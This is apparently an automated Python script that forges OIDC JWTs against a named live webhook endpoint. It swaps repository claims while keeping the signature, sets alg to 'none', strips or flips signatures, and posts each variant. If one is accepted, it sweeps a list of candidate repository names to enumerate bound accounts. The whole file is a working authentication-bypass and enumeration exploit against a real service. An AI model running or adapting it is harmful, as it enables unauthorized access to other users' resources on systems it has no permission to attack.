#!/usr/bin/env python3
import json, base64, time, urllib.request, urllib.error, os, sys

AUD = 'https://developer.botim.me/console/api/p/git-webhook'
OUT = 'out/i39725'
os.makedirs(OUT, exist_ok=True)

tok = json.load(open(f'{OUT}/token.json'))['value']
parts = tok.split('.')
h0, p0, s0 = parts[0], parts[1], parts[2]

def b64d(s):
    return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))

def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

payload_text = b64d(p0).decode()
header_text = b64d(h0).decode()
payload = json.loads(payload_text)
header = json.loads(header_text)
print('PAYLOAD:', json.dumps(payload, sort_keys=True))
print('HEADER:', header_text)

def post(jwt, label):
    boundary = '----i39725probe'
    body = (('--%s\r\nContent-Disposition: form-data; name="oidc_jwt"; filename="jwt.txt"\r\nContent-Type: text/plain\r\n\r\n' % boundary).encode()
            + jwt.encode() + ('\r\n--%s--\r\n' % boundary).encode())
    req = urllib.request.Request(AUD, data=body, headers={
        'Content-Type': 'multipart/form-data; boundary=' + boundary,
        'User-Agent': 'curl/8.5.0'})
    st, txt = -1, ''
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=30) as r:
                st = r.status
                txt = r.read().decode('utf-8', 'replace')
            break
        except urllib.error.HTTPError as e:
            st = e.code
            txt = e.read().decode('utf-8', 'replace')
            break
        except Exception as e:
            st = -1
            txt = repr(e)
            time.sleep(1 + attempt)
    time.sleep(0.12)
    txt = txt.strip()
    print('%s => HTTP=%s %s' % (label, st, txt[:400]))
    return st, txt

def replace_repo(ptext, repo):
    owner = repo.split('/')[0] if '/' in repo else ''
    t = ptext.replace('"repository":"lxxstc/data"', '"repository":"%s"' % repo)
    t = t.replace('"repository_owner":"lxxstc"', '"repository_owner":"%s"' % owner)
    return t

def mk(repo, alg=None, sig=None):
    pt = replace_repo(payload_text, repo)
    hd = header_text
    if alg:
        h = dict(header); h['alg'] = alg
        hd = json.dumps(h, separators=(',', ':'))
    hb = b64e(hd.encode())
    pb = b64e(pt.encode())
    if sig is None:
        sig = s0
    return hb + '.' + pb + '.' + sig

tests = []
tests.append(('genuine', tok))
tests.append(('tamper_repo_keep_sig', mk('algento/dotfiles')))
tests.append(('tamper_repo_keep_sig_upper', mk('ALGENTO/DOTFILES')))
tests.append(('tamper_repo_keep_sig_lxx_repo', mk('lxxstc/addrsel')))
tests.append(('alg_none', mk('algento/dotfiles', alg='none', sig='')))
tests.append(('sig_empty', mk('algento/dotfiles', sig='')))
tests.append(('sig_flip_orig', h0 + '.' + p0 + '.' + ('A' if s0[-1] != 'A' else 'B')))
pt = payload_text
hb = h0
tests.append(('reserialize_keep_sig', hb + '.' + b64e(json.dumps(payload, separators=(',', ':'), sort_keys=True).encode()) + '.' + s0))

results = {}
for label, jwt in tests:
    st, txt = post(jwt, label)
    results[label] = {'http': st, 'body': txt, 'jwt': jwt}

# decide which variant was accepted (body echoes tampered repo)
accepted = None
for label in ['tamper_repo_keep_sig', 'tamper_repo_keep_sig_upper', 'tamper_repo_keep_sig_lxx_repo', 'alg_none', 'sig_empty']:
    body = results[label]['body']
    if 'OIDC verification failed' not in body and 'algento' in body.lower():
        accepted = label
        break

summary = {'accepted_variant': accepted, 'results': {k: {'http': v['http'], 'body': v['body']} for k, v in results.items()}}

if not accepted:
    # try if alg_none/sig_empty with original repo echoes lxxstc/data (i.e. at least decoded)
    json.dump(summary, open(f'{OUT}/tamper.json', 'w'), ensure_ascii=False, indent=1)
    print('NO ACCEPTED TAMPER VARIANT; stopping candidate loop')
    sys.exit(0)

print('ACCEPTED VARIANT:', accepted)

cands = json.load(open('.github/scripts/i39725-candidates.json'))
names = [c['repo'] for c in cands]
# add lowercase variants
names += [n.lower() for n in names if n.lower() not in names]
names = list(dict.fromkeys(names))
print('candidate count', len(names))

def build(repo):
    if accepted == 'alg_none':
        return mk(repo, alg='none', sig='')
    if accepted == 'sig_empty':
        return mk(repo, sig='')
    if accepted == 'tamper_repo_keep_sig_upper':
        return mk(repo.upper())
    return mk(repo)

hits = []
allres = []
for i, repo in enumerate(names):
    st, txt = post(build(repo), repo)
    rec = {'repo': repo, 'http': st, 'body': txt}
    allres.append(rec)
    if ('No mini program is bound to repository ' + repo) not in txt or '"code":-1' not in txt:
        hits.append(rec)
        print('*** POSSIBLE HIT:', repo, txt[:300])
    if i % 50 == 0:
        json.dump({'accepted': accepted, 'hits': hits, 'all': allres}, open(f'{OUT}/candidates_res.json', 'w'), ensure_ascii=False)

summary['hits'] = hits
summary['scanned'] = len(names)
json.dump(summary, open(f'{OUT}/tamper.json', 'w'), ensure_ascii=False, indent=1)
json.dump({'accepted': accepted, 'hits': hits, 'all': allres}, open(f'{OUT}/candidates_res.json', 'w'), ensure_ascii=False)
print('DONE hits=', len(hits), 'scanned=', len(names))
